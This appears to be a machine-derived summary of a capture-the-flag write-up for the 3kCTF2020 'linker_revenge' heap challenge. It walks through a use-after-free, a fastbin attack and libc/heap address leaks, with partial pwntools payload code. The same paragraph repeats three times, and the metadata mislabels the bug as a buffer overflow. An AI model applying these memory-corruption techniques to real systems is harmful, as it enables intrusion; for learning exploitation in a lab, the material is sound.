# Linker Revenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E60498DF858B4E5A`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/3kCTF2020/linker_revenge/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/3kCTF2020/linker_revenge/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

This is heap pwn challenge with the GLIBC given 2.27, the security checks:- Since Seccomp is enabled, we will do an Open/Read/Write ROP chain to read the flag after getting the RIP control.

## Concept

The vulnerability relies in the edit_page function, there exists a UAF vulnerability which can be used to do tamper the metadata of an already free'd chunk.

## Objective

Reproduce the documented solution for Linker Revenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

checksec, file

## Phases

### exploitation: Exploitation

To exploit this challenge, first off, we take advantage of the fastbin attack, to do so, we first fill the tcache bins of the same size and then malloc 2 chunks and free those chunk, for insance let name them chunk A and chunk B respectively. Upon free'ing the chunk A & B, we overwrote the chunk[1]->fd = fake_fasbin_chunk since the chunk A & B size is 0x71, we can overwrite the Chunk A's fd to the address 0x60203d which proposed a structure of a fastbin chunk. Fastbin = [chunk A, 0x60203d] Now,

```py
payload  = b'AAA'
payload += p64(0) * 2
payload += p32(0xff) * 8           # int
payload += p32(1) * 3 + p32(0) * 5 # int
payload += p64(0x602060) # ptr[0] = &page_size
payload += p64(0x602020) # ptr[1] = free@got
payload += p64(0x6020b8) # ptr[2] = ptr[3]

edit(0, payload)
```

### exploitation: Exploitation (command 2)

To exploit this challenge, first off, we take advantage of the fastbin attack, to do so, we first fill the tcache bins of the same size and then malloc 2 chunks and free those chunk, for insance let name them chunk A and chunk B respectively. Upon free'ing the chunk A & B, we overwrote the chunk[1]->fd = fake_fasbin_chunk since the chunk A & B size is 0x71, we can overwrite the Chunk A's fd to the address 0x60203d which proposed a structure of a fastbin chunk. Fastbin = [chunk A, 0x60203d] Now,

```py
page = [0x602060, free@got, 0x6020b8]
```

### exploitation: Exploitation (command 3)

To exploit this challenge, first off, we take advantage of the fastbin attack, to do so, we first fill the tcache bins of the same size and then malloc 2 chunks and free those chunk, for insance let name them chunk A and chunk B respectively. Upon free'ing the chunk A & B, we overwrote the chunk[1]->fd = fake_fasbin_chunk since the chunk A & B size is 0x71, we can overwrite the Chunk A's fd to the address 0x60203d which proposed a structure of a fastbin chunk. Fastbin = [chunk A, 0x60203d] Now,

```py
new(0x408) # chunk 3

heap_base = u64(show(2).strip().ljust(8, b"\x00")) - 0x2290 # ptr[2] -> ptr[3] == heap_chunk  0x410
log.info(f"HEAP:   {hex(heap_base)}")

libc.address = u64(show(1).strip().ljust(8, b"\x00")) - libc.symbols['_IO_2_1_stdout_'] # ptr[1] = free@got
log.info(f"LIBC:   {hex(libc.address)}")
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/3kCTF2020/linker_revenge/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/3kCTF2020/linker_revenge/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
